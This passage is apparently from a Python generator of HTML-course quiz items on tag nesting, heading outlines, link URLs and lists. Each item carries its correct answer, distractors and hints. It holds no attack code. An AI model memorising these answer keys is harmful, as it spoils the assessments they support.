    b.truths(L, "tf-basics", [
        ("<p> end tag can be omitted when followed by another block.", True,
         "Optional end tag rules.", "Auto-closing p.", 2),
        ("<br> needs a closing </br> tag.", False,
         "br is a void element.", "Void element.", 1),
        ("Whitespace runs collapse in normal HTML rendering.", True,
         "Single space rendering.", "Collapsed whitespace.", 1),
        ("div and span have no semantic meaning.", True,
         "Generic containers.", "Generic boxes.", 1),
        ("strong and b are semantically identical.", False,
         "strong is importance; b is stylistic offset.",
         "Meaning differs.", 2),
        ("DOCTYPE html triggers standards mode.", True,
         "Modern rendering mode.", "Standards mode.", 1),
        ("Comments are visible in page source.", True,
         "Not rendered, but in source.", "Source-visible.", 1),
        ("Block elements can nest inside p.", False,
         "Parser closes p first.", "No blocks in p.", 2),
    ])
    # -- bug
    bugs = [
        ("<p>Hello <strong>world</p></strong>",
         "Close in nesting order: <p>Hello <strong>world</strong></p>",
         ["Remove strong", "Quote world", "Add br"],
         "Tags must nest properly.", "Close inner first."),
        ("<p>First paragraph<p>Second</p></p>",
         "Remove the extra </p>; paragraphs auto-close and don't nest",
         ["Add div", "Quote text", "Use br"],
         "Nested p invalid.", "Auto-close."),
        ("<div><span>Text</div></span>",
         "Fix nesting: <div><span>Text</span></div>",
         ["Remove div", "Add p", "Quote Text"],
         "Crossed tags.", "Proper nesting."),
        ("<p class=intro>Text</p> /* later class=\"intro lead\" needed */",
         "Quote attribute values, especially with spaces: class=\"intro lead\"",
         ["Remove class", "Use id", "Add style"],
         "Unquoted values can't contain spaces.", "Quote values."),
        ("<P>Uppercase tags</P>",
         "Nothing is broken; HTML tags are case-insensitive (lowercase is convention)",
         ["Page won't render", "Must be XML", "Quote text"],
         "Case-insensitive tags.", "Verify before fixing."),
        ("<p>Fish & Chips</p>",
         "Escape the ampersand: Fish &amp; Chips",
         ["Remove &", "Use &and;", "Quote Chips"],
         "Raw & can start an entity.", "Escape ampersand."),
        ("<br></br>Line",
         "Remove </br>; br is void: <br>Line",
         ["Add p", "Quote Line", "Use hr"],
         "Void element closing.", "No end tag."),
        ("<html><body><title>Page</title><p>Hi</p></body></html>",
         "Move title into head",
         ["Quote Page", "Remove title", "Add div"],
         "Title belongs in head.", "Head content."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson2(b, L):
    idx = 1
    # -- output: heading outline analysis
    for i in range(9):
        topic = TOPICS[i % len(TOPICS)]
        outlines = [
            ([1, 2, 2, 3, 2], "Valid outline: levels nest without skipping"),
            ([1, 3, 2], "Skips h2: h1 jumps straight to h3"),
            ([2, 2, 3], "No h1: document starts at h2"),
            ([1, 2, 4, 3], "Skips h3 before h4"),
            ([1, 1, 2], "Two h1 elements (allowed in HTML5 but usually one main title preferred)"),
            ([1, 2, 3, 3, 2, 3], "Valid outline with nested subsections"),
        ]
        levels, correct = outlines[i % len(outlines)]
        lines = []
        for j, lv in enumerate(levels):
            lines.append(f"<h{lv}>{topic} section {j + 1}</h{lv}>")
        code = "\n".join(lines)
        wrong = [o[1] for o in outlines if o[1] != correct][:3]
        b.output(L, "out-outline", code, correct, D(correct, wrong),
                 "Heading levels should nest in order without skipping; "
                 "the outline is how assistive tech navigates.",
                 "Trace level changes.", df(idx, i),
                 text="What is true about this heading outline?")
    # -- output: heading vs styled text
    for i in range(8):
        topic = TOPICS[(i + 3) % len(TOPICS)]
        variant = i % 4
        if variant == 0:
            code = f"<h1>{topic}</h1><p>Intro text.</p>"
            correct, wrong = ("Main heading announced as heading level 1",
                              ["Just large bold text semantically",
                               "Heading level 2", "Page title in tab"])
            expl = "h1 is the top-level heading."
        elif variant == 1:
            code = f"<p class=\"big bold\">{topic}</p><p>Intro.</p>"
            correct, wrong = ("Visually heading-like but not a heading for assistive tech/outline",
                              ["Equivalent to h1", "Heading level 1",
                               "Invalid HTML"])
            expl = "Styled paragraphs don't create outline entries."
        elif variant == 2:
            code = f"<h2>{topic}</h2><h3>Details</h3><p>Text.</p>"
            correct, wrong = ("h3 is a subsection of the h2 section",
                              ["h3 is more important than h2",
                               "Headings must start at h1 in every section element",
                               "Invalid order"])
            expl = "Higher number = deeper subsection."
        else:
            code = f"<h1>{topic}</h1><h2>Part One</h2><h2>Part Two</h2>"
            correct, wrong = ("Two sibling sections under the main heading",
                              ["Part Two nested in Part One",
                               "Invalid duplicate h2",
                               "Outline depth 3"])
            expl = "Same level = siblings."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-heading-semantics", code, correct,
                 D(correct, wrong), expl,
                 "Headings create the outline.", df(idx, i + 2),
                 text="What does this markup convey?")
    # -- output: heading choice in context
    for i in range(8):
        topic = TOPICS[(i + 5) % len(TOPICS)]
        contexts = [
            (f"Page title '{topic}', then major sections",
             "h1 for title, h2 for sections",
             ["h2 for title, h3 for sections as the outline start",
              "p styled big for title", "h6 for title"]),
            ("A card title inside a section headed by h2",
             "h3 for the card title",
             ["h1 for card title", "h2 again for every card as siblings of section",
              "strong in p as heading"]),
            ("Footer column headings under main h1/h2 structure",
             "h2 or h3 continuing the outline (or aria-label on nav)",
             ["h1 per column", "h6 for small visual size",
              "div styled bold"]),
            ("Choosing heading level by desired font size",
             "Wrong approach: choose by outline depth, style size with CSS",
             ["Correct: h1 biggest", "Use h6 for captions always",
              "Skip levels for size jumps"]),
            (f"Article '{topic}' inside main, with subsections",
             "h2 for article title, h3 for its subsections",
             ["h1 for every article on the page",
              "h4 for subsections to look smaller",
              "strong for subsection titles"]),
            ("Sidebar widget title beside main content headed by h2",
             "h2 or h3 matching its outline position, styled as needed",
             ["h6 because the widget is narrow",
              "h1 for the widget", "p styled bold as heading"]),
            ("Dialog title inside a page whose outline reaches h3",
             "h2 (or aria-labelledby) naming the dialog, not outline depth",
             ["h4 continuing page outline inside dialog",
              "No title needed", "h6 for small dialog"]),
            ("Table caption versus heading for a data table",
             "caption names the table; heading introduces the section",
             ["h3 inside the table as caption",
              "caption replaces section heading always",
              "th as the table title"]),
        ]
        context, correct, wrong = contexts[i % len(contexts)]
        outlines = [
            f"<h1>{topic}</h1>\n<h2>Overview</h2>\n<h2>Details</h2>",
            "<section>\n  <h2>Products</h2>\n"
            "  <article><h3>Trail Shoes</h3></article>\n</section>",
            "<main><h1>Shop</h1><h2>Catalog</h2></main>\n"
            "<footer><h2>Support</h2></footer>",
            "<h1>Guide</h1>\n<h2>Setup</h2>\n<h3>Install</h3>",
            f"<main>\n  <article><h2>{topic}</h2>"
            "<h3>Background</h3></article>\n</main>",
            "<main><h2>Articles</h2></main>\n"
            "<aside><h2>Newsletter</h2></aside>",
            "<dialog aria-labelledby=\"dlg-title\">\n"
            "  <h2 id=\"dlg-title\">Confirm order</h2>\n</dialog>",
            "<h2>Sales by month</h2>\n<table>\n"
            "  <caption>Monthly sales, 2026</caption>\n</table>",
        ]
        code = outlines[i % len(outlines)]
        b.output(L, "out-heading-choice", code, correct,
                 D(correct, wrong),
                 "Heading level = outline depth, not visual size.",
                 "Depth, not size.", df(idx, i + 4),
                 text=f"Best heading choice: {context}?")
    # -- output: sectioning elements outline
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<article>\n  <h2>Post title</h2>\n"
                    "  <section><h3>Comments</h3></section>\n</article>")
            correct, wrong = ("Article with h2 title and h3 subsection",
                              ["Invalid: section in article",
                               "Comments heading outranks title",
                               "No outline created"])
            expl = "Sectioning content groups headings."
        elif variant == 1:
            code = ("<nav aria-label=\"Breadcrumb\"><ol><li>Home</li>"
                    "</ol></nav>")
            correct, wrong = ("Navigation landmark labeled Breadcrumb",
                              ["Heading landmark", "Main content",
                               "Invalid aria-label on nav"])
            expl = "nav is a landmark; label distinguishes multiple navs."
        elif variant == 2:
            code = ("<header><h1>Site</h1></header>\n"
                    "<main><h2>Article</h2></main>")
            correct, wrong = ("Banner header with h1, main with h2 article heading",
                              ["Two mains", "Header inside main required",
                               "h2 invalid after h1"])
            expl = "Landmarks plus heading outline."
        else:
            code = ("<section><h2>Features</h2><p>...</p></section>\n"
                    "<section><h2>Pricing</h2><p>...</p></section>")
            correct, wrong = ("Two sibling sections with h2 headings",
                              ["Nested sections", "Invalid duplicate h2",
                               "Sections need h1 each"])
            expl = "Sibling sections share heading level."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-sectioning", code, correct, D(correct, wrong),
                 expl, "Landmarks and headings together.",
                 df(idx, i + 1), text="What structure does this create?")
    # -- mc: heading facts
    rows = [
        ("h1", "top-level heading, usually the page's main title",
         ["smallest heading", "header element", "page title in tab"]),
        ("Heading levels go…", "h1 (most important) to h6 (least)",
         ["h6 to h1 importance", "h1 to h9", "only h1-h3 valid"]),
        ("Skipping heading levels…",
         "harms outline navigation; avoid jumping h1 to h3",
         ["is required for styling", "improves SEO",
          "invalidates the page"]),
        ("Multiple h1 elements…",
         "allowed in HTML5 but a single clear h1 is usually better",
         ["always invalid", "required per section",
          "ignored by browsers"]),
        ("Heading text should be…",
         "descriptive of the section that follows",
         ["click here style", "keyword stuffed",
          "identical everywhere"]),
        ("<header> versus <h1>:",
         "header is a container (banner/intro); h1 is a heading",
         ["identical", "header is bigger heading",
          "h1 contains header"]),
        ("Screen reader heading navigation…",
         "lets users jump by heading and level, like a table of contents",
         ["reads only h1", "ignores headings",
          "requires ARIA roles on headings"]),
        ("Visual heading size is controlled by…",
         "CSS, independent of heading level",
         ["level only, cannot change", "browser zoom",
          "font tag"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-heading-facts", f"{term}: which statement is true?",
             correct, wrong, f"{term}: {correct}.",
             "Outline semantics.", df(idx, i))
    # -- mc pick
    goals = [
        ("main page title", "<h1>",
         ["<header> alone", "<title> in body", "<p class=title>"]),
        ("section heading under the h1", "<h2>",
         ["<h1> again for each section as best practice",
          "<h4> for size", "<strong>"]),
        ("subsection under an h2", "<h3>",
         ["<h2>", "<h5>", "<div>"]),
        ("site banner container", "<header>",
         ["<h1> as container", "<head>", "<main>"]),
        ("table of contents generation", "Proper nested headings h1-h6",
         ["Styled paragraphs", "divs with classes",
          "br-separated titles"]),
        ("card title in an h2 section", "<h3>",
         ["<h1>", "<h6> for small size", "<span>"]),
        ("skipping from h2 to h4 for smaller look", "Use h3 and style it smaller with CSS",
         ["Skip levels freely", "Use h6", "Use p bold"]),
        ("heading that is also a link", "<h2><a href=\"...\">Title</a></h2>",
         ["<a><h2> as the only valid pattern in all contexts",
          "<h2 href=\"...\">", "<link>Title</link>"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-heading", f"Best markup for {goal}?", correct,
             wrong, f"The markup is {correct}.",
             "Outline depth decides level.", df(idx, i + 3))
    # -- mc facts 2
    b.facts(L, "mc-outline-facts", [
        ("Document outline is used by…",
         "assistive tech, reader modes, search engines, TOC generators",
         ["only browsers' default styles", "CSS cascade",
          "JavaScript only"]),
        ("hgroup element…",
         "groups a heading with related subheading content",
         ["groups all headings", "creates navigation",
          "replaces header"]),
        ("Heading inside a link versus link inside heading:",
         "both can be valid; link inside heading is common and clear",
         ["both invalid", "heading must contain link always",
          "link must contain heading always"]),
        ("Empty headings…",
         "create confusing outline entries; remove them",
         ["improve spacing", "required placeholders",
          "ignored by AT"]),
        ("SEO and headings:",
         "descriptive headings help understanding; keyword stuffing doesn't",
         ["more h1s rank higher", "headings are ranking cheat codes",
          "headings don't matter"]),
        ("Section element should generally have…",
         "a heading identifying it (or aria-label)",
         ["a table", "an h1 always", "a footer"]),
        ("article element represents…",
         "self-contained composition (post, card, comment)",
         ["any section", "navigation", "sidebar only"]),
        ("aside represents…",
         "tangentially related content (sidebar, pull quote)",
         ["main content", "footer", "heading group"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Marketing wants the h1 smaller than h2 visually. Solution?",
         "Keep levels semantic; style sizes with CSS",
         ["Swap levels", "Use p for h1", "Skip levels"]),
        ("A page has no headings, just styled divs. Impact?",
         "Screen reader users lose navigation; outline/SEO suffer",
         ["No impact", "Faster page", "Better design"]),
        ("Blog index lists 20 post titles under an h1. Post titles are…",
         "h2 each",
         ["h1 each", "h6 each", "strong each"]),
        ("Modal dialog title heading level should…",
         "fit the page outline context (often h2) and label the dialog",
         ["always h1", "be a div", "skip to h6"]),
        ("Accordion headers should be…",
         "headings containing buttons (h3 > button pattern)",
         ["divs with click handlers only", "links",
          "strong text"]),
        ("Footer 'About us' column title after h2 sections: use…",
         "h2/h3 consistent with outline, styled small",
         ["h6 for size", "p bold as heading",
          "h1"]),
        ("Heading order audit finds h1,h2,h2,h4. Fix?",
         "Change h4 to h3 (or add the missing level structure)",
         ["Leave it", "Change h1 to h2", "Remove headings"]),
    ])
    # -- tf
    b.truths(L, "tf-headings", [
        ("h1 is the most important heading level.", True,
         "Top of outline.", "Level one.", 1),
        ("Heading level should be chosen by font size.", False,
         "By outline depth; CSS controls size.", "Depth, not size.", 2),
        ("Skipping levels harms outline navigation.", True,
         "Confusing hierarchy.", "Don't skip.", 2),
        ("Multiple h1s are always invalid HTML.", False,
         "Allowed, though usually one is clearer.", "Allowed but rare.", 2),
        ("Styled paragraphs act as headings for screen readers.", False,
         "No heading semantics.", "Semantics required.", 2),
        ("header and h1 are the same element.", False,
         "Container versus heading.", "Different elements.", 1),
        ("Headings help generate tables of contents.", True,
         "Outline structure.", "TOC from headings.", 1),
        ("h6 is deeper than h3.", True,
         "Higher number, deeper level.", "Deeper level.", 1),
    ])
    # -- bug
    bugs = [
        ("<h1>Title</h1><h3>Section</h3>",
         "Use h2 for the section (don't skip levels)",
         ["Quote Title", "Remove h1", "Add br"],
         "Skipped heading level.", "Sequential levels."),
        ("<p class=\"h1\">Page Title</p>",
         "Use a real <h1> for the main heading",
         ["Add more classes", "Quote text", "Use div"],
         "Styled paragraph isn't a heading.", "Real heading."),
        ("<h2>Section</h1>",
         "Match closing tag: </h2>",
         ["Remove heading", "Quote Section", "Add p"],
         "Mismatched tags.", "Matching close."),
        ("<h1>One</h1><h1>Two</h1><h1>Three</h1> /* three main titles */",
         "Use one h1 and h2 for the others (clearer outline)",
         ["Invalid HTML that won't render", "Quote titles",
          "Remove headings"],
         "Outline clarity.", "One main title."),
        ("<h6>Important announcement</h6> /* chosen for small size */",
         "Choose level by outline position and style size with CSS",
         ["h6 means important", "Add strong as level fix",
          "Quote text"],
         "Size-driven level choice.", "Depth decides."),
        ("<header><h1>Site</h1><nav>...</nav></header>",
         "Nothing is wrong; banner with heading and navigation",
         ["header can't contain nav", "h1 must be in main",
          "nav needs heading"],
         "Valid landmark structure.", "Verify before fixing."),
        ("<h2></h2><p>Content</p>",
         "Remove the empty heading or give it text",
         ["Add spaces", "Quote content", "Use h3 empty"],
         "Empty outline entry.", "No empty headings."),
        ("<div class=\"heading\">Features</div><p>...</p>",
         "Use a heading element at the right level, e.g. <h2>Features</h2>",
         ["Add role=heading without level as complete fix",
          "Quote Features", "Use span"],
         "Div isn't a heading.", "Semantic heading."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson3(b, L):
    idx = 2
    # -- output: URL resolution
    cases = [
        ("https://example.com/blog/post.html", "about.html"),
        ("https://example.com/blog/post.html", "../index.html"),
        ("https://example.com/blog/", "images/pic.png"),
        ("https://example.com/blog/post.html", "/static/app.css"),
        ("https://example.com/a/b/c.html", "../../d.html"),
        ("https://example.com/a/b/", "?page=2"),
        ("https://example.com/a/b.html", "#comments"),
        ("https://example.com/a/b.html", "//cdn.example.net/lib.js"),
        ("https://example.com/a/b.html", "c.html?x=1#top"),
    ]
    for i in range(9):
        base, href = cases[i % len(cases)]
        correct = urljoin(base, href)
        wrong = [urljoin(base, href.lstrip("/")),
                 base.rsplit("/", 1)[0] + "/" + href,
                 "https://example.com/" + href.lstrip("./")]
        code = (f"<!-- page URL: {base} -->\n"
                f"<a href=\"{href}\">Link</a>")
        b.output(L, "out-url-resolve", code, correct, D(correct, wrong),
                 "Relative URLs resolve against the page URL: path "
                 "segments merge, .. goes up, / is root-relative, ? keeps "
                 "path, # keeps path+query.",
                 "Resolve against the base URL.", df(idx, i),
                 text="What absolute URL does this link point to?")
    # -- output: link types / behavior
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = "<a href=\"https://example.org\" target=\"_blank\" rel=\"noopener\">External</a>"
            correct, wrong = ("Opens in a new tab; opener access blocked",
                              ["Opens in same tab", "Downloads the page",
                               "New window without security benefit"])
            expl = "target=_blank plus rel=noopener."
        elif variant == 1:
            code = "<a href=\"mailto:hello@example.com?subject=Hi\">Email us</a>"
            correct, wrong = ("Opens mail client addressed to hello@example.com with subject Hi",
                              ["Sends email directly", "Opens a web page",
                               "Invalid href"])
            expl = "mailto links hand off to the mail client."
        elif variant == 2:
            code = "<a href=\"tel:+1234567890\">Call us</a>"
            correct, wrong = ("Offers to call the number (dialer on mobile)",
                              ["Opens a web page", "Sends SMS",
                               "Invalid href"])
            expl = "tel: links invoke calling apps."
        else:
            code = "<a href=\"report.pdf\" download>Download report</a>"
            correct, wrong = ("Downloads report.pdf instead of navigating (same-origin)",
                              ["Opens PDF in new tab always",
                               "Prints the PDF", "Invalid attribute"])
            expl = "download attribute suggests saving the resource."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-link-types", code, correct, D(correct, wrong),
                 expl, "Scheme/attribute behavior.", df(idx, i + 2),
                 text="What happens when clicked?")
    # -- output: fragment / id targeting
    for i in range(8):
        topic = TOPICS[i % len(TOPICS)]
        variant = i % 4
        if variant == 0:
            code = (f"<a href=\"#pricing\">Pricing</a>\n"
                    f"<section id=\"pricing\"><h2>Pricing</h2></section>")
            correct, wrong = ("Scrolls to the pricing section; URL gains #pricing",
                              ["Reloads the page", "Opens new tab",
                               "No effect without JS"])
            expl = "Fragment links target element ids."
        elif variant == 1:
            code = "<a href=\"#\">Back to top link</a>"
            correct, wrong = ("Navigates to top of page / empty fragment (often a placeholder smell)",
                              ["Reloads from server", "Invalid href",
                               "Opens homepage"])
            expl = "Bare # is an empty fragment."
        elif variant == 2:
            code = (f"<a href=\"/docs/{topic.lower().replace(' ', '-')}"
                    f"#install\">Install</a>")
            correct, wrong = ("Loads the docs page and jumps to #install fragment",
                              ["Only jumps if already on page",
                               "Downloads docs", "Invalid URL"])
            expl = "Path plus fragment: navigate then scroll."
        else:
            code = ("<a href=\"#missing\">Jump</a>\n"
                    "<!-- no element with id=missing -->")
            correct, wrong = ("URL fragment updates but nothing scrolls (no target)",
                              ["Error page", "Scrolls to top always",
                               "JavaScript required error"])
            expl = "Missing fragment target is a no-op scroll."
        b.output(L, "out-fragment", code, correct, D(correct, wrong),
                 expl, "Fragment targets by id.", df(idx, i + 4),
                 text="What happens when clicked?")
    # -- output: link text / accessible name
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = "<a href=\"/pricing\">See pricing plans</a>"
            correct, wrong = ("Accessible name: 'See pricing plans' (descriptive)",
                              ["Accessible name: /pricing",
                               "No accessible name", "Name: link"])
            expl = "Link text is its accessible name."
        elif variant == 1:
            code = "<a href=\"/report\">Click here</a>"
            correct, wrong = ("Accessible name 'Click here' — meaningless out of context",
                              ["Descriptive name", "Name from href",
                               "Invalid link"])
            expl = "Generic link text fails out-of-context navigation."
        elif variant == 2:
            code = ("<a href=\"/home\"><img src=\"logo.png\" "
                    "alt=\"Acme home\"></a>")
            correct, wrong = ("Accessible name from img alt: 'Acme home'",
                              ["No name; image link unlabeled",
                               "Name: logo.png", "Name: home"])
            expl = "Image alt contributes to link name."
        else:
            code = ("<a href=\"/settings\" aria-label=\"Settings\">"
                    "<svg aria-hidden=\"true\">...</svg></a>")
            correct, wrong = ("Accessible name 'Settings' from aria-label",
                              ["No name", "Name from SVG",
                               "Invalid aria-label on link"])
            expl = "Icon-only links need an accessible name."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-link-name", code, correct, D(correct, wrong),
                 expl, "Link purpose from name.", df(idx, i + 1),
                 text="What is the link's accessible name/quality?")
    # -- mc: href facts
    rows = [
        ("href", "the link destination URL",
         ["link text", "link color", "hover behavior"]),
        ("target=\"_blank\"", "open in a new tab/window",
         ["open in same tab", "download", "open in iframe"]),
        ("rel=\"noopener\"", "prevent new page accessing window.opener",
         ["search engine instruction only", "preload the page",
          "disable the link"]),
        ("Absolute URL", "full scheme + host + path, e.g. https://example.com/a",
         ["starts with /", "starts with #", "relative path"]),
        ("Root-relative URL /about", "path from domain root regardless of current page",
         ["relative to current folder", "fragment link",
          "external link"]),
        ("Fragment URL #section", "same-page jump to element with that id",
         ["new page", "query string", "download"]),
        ("mailto: link", "opens mail client with address",
         ["sends email server-side", "validates email",
          "opens webmail always"]),
        ("download attribute", "suggests downloading the linked resource",
         ["forces download cross-origin always", "preloads file",
          "opens in new tab"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-href-facts", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "Link anatomy.", df(idx, i))
    # -- mc pick
    goals = [
        ("link to the about page in the same folder", "<a href=\"about.html\">About</a>",
         ["<a href=\"/about.html\"> as same-folder relative",
          "<link href=\"about.html\">About</link>",
          "<a src=\"about.html\">About</a>"]),
        ("link to homepage from any page", "<a href=\"/\">Home</a>",
         ["<a href=\"index.html\"> from deep pages as root",
          "<a href=\"#home\">", "<a href=\"home\">"]),
        ("external link in new tab safely",
         "<a href=\"https://example.org\" target=\"_blank\" rel=\"noopener\">",
         ["<a href=\"https://example.org\" target=\"new\">",
          "<a href=\"https://example.org\" rel=\"blank\">",
          "<a href=\"example.org\">"]),
        ("email link", "<a href=\"mailto:hi@example.com\">hi@example.com</a>",
         ["<a href=\"email:hi@example.com\">",
          "<a mailto=\"hi@example.com\">",
          "<mail>hi@example.com</mail>"]),
        ("jump to FAQ section on same page", "<a href=\"#faq\">FAQ</a> with id=\"faq\" target",
         ["<a href=\"faq\">", "<a href=\"/faq#\">",
          "<a name=\"faq\">FAQ</a> as the link"]),
        ("phone link", "<a href=\"tel:+1234567890\">Call</a>",
         ["<a href=\"phone:+123\">", "<a tel=\"+123\">",
          "<call>+123</call>"]),
        ("descriptive link text", "<a href=\"/guide\">Read the setup guide</a>",
         ["<a href=\"/guide\">Click here</a>",
          "<a href=\"/guide\">Here</a>",
          "<a href=\"/guide\">Link</a>"]),
        ("button that navigates to another page", "<a href=\"/next\" class=\"btn\">Next</a> styled as button",
         ["<button onclick> as semantic navigation",
          "<div onclick>", "<span href>"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-link", f"Best markup for {goal}?", correct, wrong,
             f"The markup is {correct}.", "Links navigate; buttons act.",
             df(idx, i + 3))
    # -- mc facts 2
    b.facts(L, "mc-link-advanced", [
        ("Links versus buttons:",
         "links navigate to URLs; buttons perform actions",
         ["interchangeable", "buttons navigate better",
          "links submit forms"]),
        ("Visited link styling :visited is limited because…",
         "privacy: only color-ish properties, to prevent history sniffing",
         ["browser bug", "CSS specificity",
          "links can't be styled"]),
        ("rel=\"noreferrer\" additionally…",
         "hides the Referer header from the destination",
         ["blocks indexing", "preloads page",
          "opens new tab"]),
        ("<base href> element…",
         "sets base URL for relative links (use carefully; affects fragments)",
         ["sets page title", "required for links",
          "defines navigation"]),
        ("Link prefetch/preload hints…",
         "can speed navigation but waste bandwidth if overused",
         ["required for links", "replace href",
          "block rendering"]),
        ("Anchor without href…",
         "is a placeholder, not focusable/clickable as a link",
         ["links to top", "invalid HTML always",
          "acts as button"]),
        ("URL encoding: spaces in href should be…",
         "%20 encoded (browsers fix up, but explicit is correct)",
         ["left as spaces in valid URLs", "replaced with + in paths always",
          "removed"]),
        ("HTTPS links from an HTTPS page avoid…",
         "mixed-content warnings and downgrade risks",
         ["SEO penalties only", "slow DNS",
          "fragment issues"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("'Click here' links throughout docs. Improve by…",
         "Descriptive text naming the destination",
         ["Bold click here", "Add title attribute as the fix",
          "Underline more"]),
        ("External links opening new tabs without warning annoy users. "
         "Guidance?",
         "Prefer same-tab; if new tab, indicate it in text/icon",
         ["Always new tab", "Never link externally",
          "Use JavaScript windows"]),
        ("A div with click handler navigates. Replace with…",
         "A real <a href> for keyboard, context menu, and semantics",
         ["span with tabindex only", "button for navigation",
          "Keep div, add cursor pointer"]),
        ("Relative links break when pages move deeper. Robust choice?",
         "Root-relative paths (/about) or consistent base handling",
         ["More ../ segments guessed", "Absolute production URLs in dev",
          "Fragment links"]),
        ("Logo link has no text. Accessible name via…",
         "img alt or aria-label on the link",
         ["title attribute only", "href value",
          "CSS content"]),
        ("Download link to cross-origin file ignores download attribute "
         "because…",
         "download only works same-origin (or blob/data URLs)",
         ["attribute misspelled", "PDFs can't download",
          "target missing"]),
        ("Link color alone distinguishes links in body text. Accessibility?",
         "Add underline or another non-color cue",
         ["Color alone is fine", "Make links bold only",
          "Remove link styling"]),
    ])
    # -- tf
    b.truths(L, "tf-links", [
        ("href sets the link destination.", True,
         "Hypertext reference.", "Destination URL.", 1),
        ("../ goes up one folder in relative URLs.", True,
         "Parent directory segment.", "Up one level.", 2),
        ("Root-relative /about resolves from domain root.", True,
         "Leading slash meaning.", "From root.", 2),
        ("target=_blank should pair with rel=noopener.", True,
         "Opener security (modern browsers imply noopener, explicit is clear).",
         "Safe new tab.", 2),
        ("Buttons and links are interchangeable semantically.", False,
         "Navigate versus act.", "Different jobs.", 2),
        ("Fragment links need a matching id target to scroll.", True,
         "Id targeting.", "Matching id.", 1),
        ("mailto links send email directly from the browser.", False,
         "They open a mail client.", "Client handoff.", 1),
        ("Descriptive link text helps screen reader navigation.", True,
         "Links list out of context.", "Meaningful names.", 2),
    ])
    # -- bug
    bugs = [
        ("<a href=about.html>About</a> /* later needs query string with spaces */",
         "Quote the href value: href=\"about.html\"",
         ["Remove href", "Use src", "Quote About"],
         "Unquoted attribute fragility.", "Quote values."),
        ("<a src=\"/about\">About</a>",
         "Links use href, not src: <a href=\"/about\">",
         ["Quote /about", "Add target", "Use link element"],
         "Wrong attribute.", "href for anchors."),
        ("<a href=\"https://example.org\" target=\"blank\">External</a>",
         "target=\"_blank\" with underscore, plus rel=\"noopener\"",
         ["target=\"new\" as standard", "Remove target",
          "Quote External"],
         "Named window versus _blank.", "Underscore keyword."),
        ("<a href=\"#pricing\">Pricing</a> <!-- section id=\"price\" -->",
         "Fragment must match an id: use #price or rename id to pricing",
         ["Add JavaScript scroll", "Quote pricing",
          "Use /pricing as fragment"],
         "Id mismatch.", "Match the id."),
        ("<a href=\"www.example.com\">Example</a>",
         "Add scheme: https://www.example.com (otherwise treated as relative path)",
         ["Quote URL", "Add target", "Remove www as the fix"],
         "Missing scheme = relative.", "Scheme required."),
        ("<a href=\"/guide\">Click here</a>",
         "Use descriptive text: Read the guide",
         ["Bold it", "Add title as complete fix",
          "Underline it"]),
        ("<a href=\"mailto:hi@example.com\">Email</a>",
         "Nothing is wrong; valid mailto link",
         ["mailto invalid", "Needs target", "Quote Email"]),
        ("<div onclick=\"location='/next'\">Next</div>",
         "Use <a href=\"/next\">Next</a> for navigation semantics",
         ["Add cursor: pointer as complete fix",
          "Quote /next", "Use span"]),
    ]
    # fix tuples missing expl/hint in last entries
    fixed = []
    for row in bugs:
        if len(row) == 3:
            row = row + ("See explanation in the correct option.",
                         "Check link semantics.")
        fixed.append(row)
    for i, (code, correct, wrong, expl, hint) in enumerate(fixed):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson4(b, L):
    idx = 3
    # -- output: list structure / nesting
    for i in range(9):
        topic = TOPICS[i % len(TOPICS)]
        variant = i % 4
        if variant == 0:
            code = ("<ul>\n  <li>Apples</li>\n  <li>Pears</li>\n"
                    "  <li>Plums</li>\n</ul>")
            correct, wrong = ("Bulleted list of three items",
                              ["Numbered list", "Definition list",
                               "Three paragraphs"])
            expl = "ul = unordered (bulleted) list."
        elif variant == 1:
            code = ("<ol>\n  <li>Mix</li>\n  <li>Bake</li>\n"
                    "  <li>Serve</li>\n</ol>")
            correct, wrong = ("Numbered list: 1 Mix, 2 Bake, 3 Serve",
                              ["Bulleted list", "Alphabetical list",
                               "Reversed numbers"])
            expl = "ol = ordered list, numbered by default."
        elif variant == 2:
            code = ("<ul>\n  <li>Fruit\n    <ul>\n      <li>Apple</li>\n"
                    "      <li>Pear</li>\n    </ul>\n  </li>\n"
                    "  <li>Vegetables</li>\n</ul>")
            correct, wrong = ("Nested list: Fruit contains Apple/Pear sublist",
                              ["Flat list of four",
                               "Invalid nesting",
                               "Apple/Pear are siblings of Fruit"])
            expl = "Nested list goes inside an li."
        else:
            code = ("<dl>\n  <dt>HTML</dt>\n  <dd>Markup language</dd>\n"
                    "  <dt>CSS</dt>\n  <dd>Style language</dd>\n</dl>")
            correct, wrong = ("Definition list pairing terms with descriptions",
                              ["Bulleted list", "Table",
                               "Numbered list"])
            expl = "dl/dt/dd = description list."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-list-structure", code, correct,
                 D(correct, wrong), expl,
                 "List element meanings.", df(idx, i),
                 text="What renders?")
    # -- output: ol start/reversed/type markers
    for i in range(8):
        start = [1, 5, 0, 10][i % 4]
        variant = i % 4
        if variant == 0:
            code = (f"<ol start=\"{start}\">\n  <li>First</li>\n"
                    f"  <li>Second</li>\n  <li>Third</li>\n</ol>")
